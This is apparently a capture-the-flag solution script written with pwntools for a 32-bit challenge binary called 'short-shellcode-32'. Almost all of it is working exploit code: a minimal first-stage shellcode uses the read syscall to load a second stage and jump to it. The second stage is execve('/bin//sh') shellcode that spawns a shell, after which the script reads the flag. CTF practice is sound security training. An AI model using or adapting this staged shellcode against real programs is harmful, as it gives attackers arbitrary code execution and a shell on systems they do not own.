from pwn import *
import re

context.arch = 'i386'

# I used the read syscall to get more bytes of assembly into memory
# and jump to it

stage1 = asm('''
    .att_syntax
    movb $0x3, %al /* read syscall, al instead of eax to save bytes */
    movl %esi, %ecx
    movb $0x7f, %dl /* max bytes to read, dl instead of edx to save bytes */
    int $0x80
    jmp *%ecx
''')

with open("shellcode.bin", "wb") as f:
    f.write(stage1)

io = process('./short-shellcode-32')

# Standard 32 bit shellcode from previous challenges
stage2 = asm('''
    .att_syntax    
    xor %edx, %edx
    push %edx
    push $0x68732f2f
    push $0x6e69622f
    mov %esp, %ebx
    xor %ecx, %ecx
    push $11
    pop %eax
    int $0x80
''')

sleep(0.5)
io.send(stage2)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
